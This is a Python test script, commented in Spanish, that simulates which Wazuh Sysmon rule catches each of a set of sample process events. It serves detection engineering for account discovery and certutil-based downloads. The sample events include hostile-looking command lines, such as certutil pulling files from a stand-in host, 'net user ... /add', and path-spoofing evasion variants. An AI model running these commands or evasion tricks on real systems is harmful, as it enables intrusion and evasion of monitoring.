#!/usr/bin/env python3
"""Simula por qué rama del árbol de reglas de Sysmon EID 1 de Wazuh baja un evento.

Uso:
    curl -sSLo 0800-sysmon_id_1.xml \
      https://raw.githubusercontent.com/wazuh/wazuh/v4.14.10/ruleset/rules/0800-sysmon_id_1.xml
    python3 scripts/pruebas/simular-arbol-sysmon.py 0800-sysmon_id_1.xml t1087
    python3 scripts/pruebas/simular-arbol-sysmon.py 0800-sysmon_id_1.xml t1105

Qué modela (aproximación, no sustituye a la prueba real ni a wazuh-logtest):
  - analysisd prueba las hijas de una regla en orden de carga y baja por la PRIMERA que coincide;
    las reglas propias se cargan después de las oficiales.
  - Hijas de 61603 (base de sysmon_event1): las reglas con <if_group>sysmon_event1</if_group> y las
    que listan 61603 en <if_sid>.
  - Solo evalúa <field> (pcre2 con (?i) inicial, o texto literal) y el atributo negate="yes".
    Ignora <match>, <regex>, frecuencia, listas y opciones. Una expresión PCRE2 que Python no
    entiende se trata como "no coincide" y se informa.
  - Cada caso se prueba con las rutas en barra simple y en barra doble: en el indexer, los campos
    de Windows llegan con cada barra invertida duplicada (comprobado el 2026-12-06).
Fuente del orden de evaluación: comportamiento observado en este proyecto (reglas 100951 v1/v2 y
100960, ver sus cabeceras) y https://documentation.wazuh.com/current/user-manual/ruleset/ruleset-xml-syntax/rules.html
"""
import os
import re
import sys

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..'))
ERRORES = set()


def leer_reglas(texto):
    reglas = []
    for r in re.finditer(r'<rule id="(\d+)" level="(\d+)"[^>]*>(.*?)</rule>', texto, re.S):
        rid, lvl, cuerpo = r.groups()
        ifs = re.search(r'<if_sid>(.*?)</if_sid>', cuerpo)
        ifg = re.search(r'<if_group>(.*?)</if_group>', cuerpo)
        reglas.append(dict(
            id=rid, lvl=int(lvl),
            ifs=[s.strip() for s in ifs.group(1).split(',')] if ifs else [],
            ifg=ifg.group(1).strip() if ifg else None,
            fields=re.findall(r'<field name="([^"]+)"([^>]*)>(.*?)</field>', cuerpo, re.S)))
    return reglas


def coincide(ev, nombre, attrs, valor):
    dato = ev.get(nombre.replace('win.eventdata.', ''), '')
    if 'pcre2' in attrs:
        flags = re.I if valor.startswith('(?i)') else 0
        try:
            ok = re.search(valor[4:] if flags else valor, dato, flags) is not None
        except re.error:
            ERRORES.add(valor[:60])
            ok = False
    else:
        ok = valor in dato
    return (not ok) if 'negate="yes"' in attrs else ok


def bajar(reglas, ev, padre='61603', camino=None):
    camino = camino or ['61603']
    for r in reglas:
        es_hija = (padre == '61603' and r['ifg'] == 'sysmon_event1') or padre in r['ifs']
        if es_hija and all(coincide(ev, *f) for f in r['fields']):
            return bajar(reglas, ev, r['id'], camino + ['%s(L%d)' % (r['id'], r['lvl'])])
    return camino


W = 'C:\\Windows\\System32\\'
PS = W + 'WindowsPowerShell\\v1.0\\powershell.exe'
CMD = W + 'cmd.exe'
URL = 'https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/LICENSE.txt'

CONJUNTOS = {
    't1087': dict(
        archivo='detections/wazuh/t1087_t1033_descubrimiento_cuentas.xml',
        base=dict(image=W + 'net.exe', originalFileName='net.exe', commandLine='net  user',
                  parentImage=CMD, parentCommandLine='"' + CMD + '" '),
        casos=[
            ('net user, cmd', {}, '100970'),
            ('net user (ruta completa)', dict(commandLine='"C:\\WINDOWS\\system32\\net.exe" user'), '100970'),
            ('net user, cmd /c', dict(parentCommandLine='cmd.exe /c net user'), '100970'),
            ('net user, powershell', dict(parentImage=PS), '100970'),
            ('net user Administrador', dict(commandLine='net  user Administrador'), '100970'),
            ('net localgroup "Users"', dict(commandLine='net  localgroup "Users"'), '100970'),
            ('net localgroup', dict(commandLine='net  localgroup'), '100970'),
            ('NET USER mayusculas', dict(commandLine='NET USER'), '100970'),
            ('net.exe renombrado', dict(image='C:\\tmp\\n.exe', commandLine='n.exe user'), '100970'),
            ('FP agente wazuh', dict(parentImage='C:\\Program Files (x86)\\ossec-agent\\wazuh-agent.exe'), None),
            ('FP agente wazuh (minusculas)', dict(parentImage='c:\\program files (x86)\\ossec-agent\\wazuh-agent.exe'), None),
            ('evasion: agente falso en Public', dict(parentImage='C:\\Users\\Public\\ossec-agent\\wazuh-agent.exe'), '100970'),
            ('evasion: agente falso en D:', dict(parentImage='D:\\Program Files (x86)\\ossec-agent\\wazuh-agent.exe'), '100970'),
            ('net user x /add', dict(commandLine='net  user x P4ss /add'), None),
            ('net user x /delete', dict(commandLine='net  user x /delete'), None),
            ('net user /domain', dict(commandLine='net  user /domain'), None),
            ('net start wazuh', dict(commandLine='net  start Wazuh'), None),
            ('net use', dict(commandLine='net  use \\\\srv\\c'), None),
            ('net view, cmd /c', dict(commandLine='net  view', parentCommandLine='cmd.exe /c net view'), None),
            ('net1 hijo de net', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine=W + 'net1  user', parentImage=W + 'net.exe'), None),
            ('net1 hijo de net (WINDOWS\\system32)', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine='net1  user', parentImage='C:\\WINDOWS\\system32\\net.exe'), None),
            ('net1 hijo de net (SysWOW64)', dict(image='C:\\Windows\\SysWOW64\\net1.exe', originalFileName='net1.exe', commandLine='net1  user', parentImage='C:\\Windows\\SysWOW64\\net.exe'), None),
            ('evasion: net.exe falso en Public lanza net1', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine='net1 user', parentImage='C:\\Users\\Public\\net.exe'), '100971'),
            ('evasion: net.exe falso bajo otra ruta System32', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine='net1 user', parentImage='C:\\tmp\\Windows\\System32\\net.exe'), '100971'),
            ('net1 directo, cmd', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine='net1 user'), '100971'),
            ('net1 directo, cmd /c', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine='net1 localgroup', parentCommandLine='cmd /c net1 localgroup'), '100971'),
            ('net1 directo, powershell', dict(image=W + 'net1.exe', originalFileName='net1.exe', commandLine='"C:\\WINDOWS\\system32\\net1.exe" user', parentImage=PS), '100971'),
            ('whoami /all, cmd', dict(image=W + 'whoami.exe', originalFileName='whoami.exe', commandLine='whoami  /all'), '100972'),
            ('whoami, cmd /c', dict(image=W + 'whoami.exe', originalFileName='whoami.exe', commandLine='whoami', parentCommandLine='cmd.exe /c whoami'), '100972'),
            ('whoami /priv, powershell', dict(image=W + 'whoami.exe', originalFileName='whoami.exe', commandLine='"C:\\WINDOWS\\system32\\whoami.exe" /priv', parentImage=PS), '100972'),
            ('whoami renombrado', dict(image='C:\\tmp\\w.exe', originalFileName='whoami.exe', commandLine='w.exe'), '100972'),
            ('Battle.net.exe (control)', dict(image='C:\\Games\\Battle.net.exe', originalFileName='Battle.net.exe', commandLine='"Battle.net.exe" --user x'), None),
        ]),
    't1105': dict(
        archivo='detections/wazuh/t1105_certutil_descarga.xml',
        base=dict(image=W + 'certutil.exe', originalFileName='CertUtil.exe',
                  commandLine='certutil  -urlcache -split -f ' + URL + ' Atomic-license.txt',
                  parentImage=CMD, parentCommandLine='"' + CMD + '" '),
        casos=[
            ('ART urlcache, cmd /c', dict(parentCommandLine='cmd /c certutil -urlcache -split -f ' + URL + ' Atomic-license.txt'), '100980'),
            ('urlcache, cmd interactivo', {}, '100980'),
            ('urlcache, powershell', dict(parentImage=PS, commandLine='"C:\\WINDOWS\\system32\\certutil.exe" -urlcache -split -f ' + URL + ' a.txt'), '100980'),
            ('ART verifyctl, powershell', dict(parentImage=PS, commandLine='"C:\\WINDOWS\\system32\\certutil.exe" -verifyctl -split -f ' + URL), '100980'),
            ('/urlcache con barra', dict(commandLine='certutil /urlcache /f ' + URL + ' a.txt'), '100980'),
            ('URL entre comillas', dict(commandLine='certutil -urlcache -f "' + URL + '" a.ps1'), '100980'),
            ('MAYUSCULAS', dict(commandLine='CERTUTIL -URLCACHE -F HTTP://X.EXAMPLE/A.ZIP A.ZIP'), '100980'),
            ('padre wscript', dict(parentImage=W + 'wscript.exe', parentCommandLine='wscript x.vbs'), '100980'),
            ('wscript + copia en Temp', dict(image='C:\\Users\\u\\AppData\\Local\\Temp\\certutil.exe', parentImage=W + 'wscript.exe', parentCommandLine='wscript x.vbs'), '100980'),
            ('padre en Temp', dict(parentImage='C:\\Windows\\Temp\\x.exe', parentCommandLine='C:\\Windows\\Temp\\x.exe'), '100980'),
            ('.exe -> oficial 92075', dict(commandLine='certutil -urlcache -split -f http://x.example/a.exe a.exe'), '92075'),
            ('renombrado -> oficial 92016', dict(image='C:\\tmp\\c.exe', commandLine='c.exe -urlcache -f ' + URL + ' a.txt'), '92016'),
            ('NEG -hashfile', dict(commandLine='certutil -hashfile a.iso SHA256'), None),
            ('NEG -urlcache * (listar)', dict(commandLine='certutil -urlcache *'), None),
            ('NEG -decode', dict(commandLine='certutil -decode a.b64 a.txt'), None),
            ('NEG otro binario con url', dict(image=W + 'curl.exe', originalFileName='curl.exe', commandLine='curl -urlcache ' + URL), None),
        ]),
}


def main():
    if len(sys.argv) != 3 or sys.argv[2] not in CONJUNTOS:
        sys.exit(__doc__)
    oficial = open(sys.argv[1], encoding='utf-8').read()
    conj = CONJUNTOS[sys.argv[2]]
    propias = open(os.path.join(REPO, conj['archivo']), encoding='utf-8').read()
    reglas = leer_reglas(oficial) + leer_reglas(propias)
    print('Reglas cargadas:', len(reglas))
    fallos = 0
    for modo, doble in (('barra simple', False), ('barra doble (dato real)', True)):
        print('==', modo)
        ok = 0
        for nombre, cambios, esperado in conj['casos']:
            ev = dict(conj['base'], **cambios)
            if doble:
                ev = {k: v.replace('\\', '\\\\') for k, v in ev.items()}
            camino = bajar(reglas, ev)
            final = camino[-1].split('(')[0]
            obtenido = final if (final.startswith('1009') or final == esperado) else None
            ok += obtenido == esperado
            print(('OK    ' if obtenido == esperado else 'FALLO ') + f'{nombre:30s} -> ' + ' > '.join(camino))
        print(f'{ok}/{len(conj["casos"])}')
        fallos += len(conj['casos']) - ok
    if ERRORES:
        print('Expresiones PCRE2 no evaluables en Python (tratadas como no coincidentes):', ERRORES)
    sys.exit(1 if fallos else 0)


if __name__ == '__main__':
    main()
